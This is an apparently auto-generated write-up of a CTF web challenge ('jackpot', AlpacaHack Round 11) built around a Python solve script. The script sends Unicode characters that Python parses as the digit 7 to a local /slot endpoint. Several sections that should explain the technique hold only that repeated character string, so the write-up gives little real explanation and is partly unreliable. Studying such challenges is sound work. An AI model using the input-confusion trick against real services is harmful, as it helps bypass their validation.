# solution

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-DA73A8A4D54E116B`
> Repository: jesusgavancho/my-ctf-challenges
> Original path: challenges/202505_AlpacaHack_Round_11/web/jackpot/solution/solve.py
> Source: https://github.com/jesusgavancho/my-ctf-challenges/blob/325bbde6aaf1b2b2d07f3ddedf734094af81ec94/challenges/202505_AlpacaHack_Round_11/web/jackpot/solution/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** My CTF Challenges
**Difficulty:** 

## Description

7٧۷߇७৭੭૭୭௭౭೭൭෭๗໗༧၇႗៧᠗᥍᧗᪇᪗᭗᮷᱇᱗꘧꣗꤇꧗꧷꩗꯷７𐒧𐴷𑁭𑃷𑄽𑇗𑋷𑑗𑓗𑙗𑛇𑜷𑣧𑥗𑱗𑵗𑶧𑽗𖩧𖫇𖭗𝟕𝟟𝟩𝟳𝟽𞅇𞋷𞓷𞥗🯷

## Concept

7٧۷߇७৭੭૭୭௭౭೭൭෭๗໗༧၇႗៧᠗᥍᧗᪇᪗᭗᮷᱇᱗꘧꣗꤇꧗꧷꩗꯷７𐒧𐴷𑁭𑃷𑄽𑇗𑋷𑑗𑓗𑙗𑛇𑜷𑣧𑥗𑱗𑵗𑶧𑽗𖩧𖫇𖭗𝟕𝟟𝟩𝟳𝟽𞅇𞋷𞓷𞥗🯷

## Objective

Use the documented solution script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solution
- web_exploitation

## Phases

### analysis: Review the documented script

7٧۷߇७৭੭૭୭௭౭೭൭෭๗໗༧၇႗៧᠗᥍᧗᪇᪗᭗᮷᱇᱗꘧꣗꤇꧗꧷꩗꯷７𐒧𐴷𑁭𑃷𑄽𑇗𑋷𑑗𑓗𑙗𑛇𑜷𑣧𑥗𑱗𑵗𑶧𑽗𖩧𖫇𖭗𝟕𝟟𝟩𝟳𝟽𞅇𞋷𞓷𞥗🯷

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solution

Run the documented solution script with challenge-specific values.

```python
import os
import httpx

HOST = os.getenv("HOST", "localhost")
PORT = int(os.getenv("PORT", 3000))

client = httpx.Client(base_url=f"http://{HOST}:{PORT}")

candidates = ""
for i in range(0, 0x10FFFF + 1):
    c = chr(i)
    try:
        if int(c) == 7:
            candidates += c
    except:
        pass

print(f"{candidates = }")
# 7٧۷߇७৭੭૭୭௭౭೭൭෭๗໗༧၇႗៧᠗᥍᧗᪇᪗᭗᮷᱇᱗꘧꣗꤇꧗꧷꩗꯷７𐒧𐴷𑁭𑃷𑄽𑇗𑋷𑑗𑓗𑙗𑛇𑜷𑣧𑥗𑱗𑵗𑶧𑽗𖩧𖫇𖭗𝟕𝟟𝟩𝟳𝟽𞅇𞋷𞓷𞥗🯷

res = client.get("/slot", params={"candidates": candidates[:10]})
print(res.json())
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `jesusgavancho/my-ctf-challenges`
- Path: `challenges/202505_AlpacaHack_Round_11/web/jackpot/solution/solve.py`
- Commit: `325bbde6aaf1b2b2d07f3ddedf734094af81ec94`
- URL: https://github.com/jesusgavancho/my-ctf-challenges/blob/325bbde6aaf1b2b2d07f3ddedf734094af81ec94/challenges/202505_AlpacaHack_Round_11/web/jackpot/solution/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
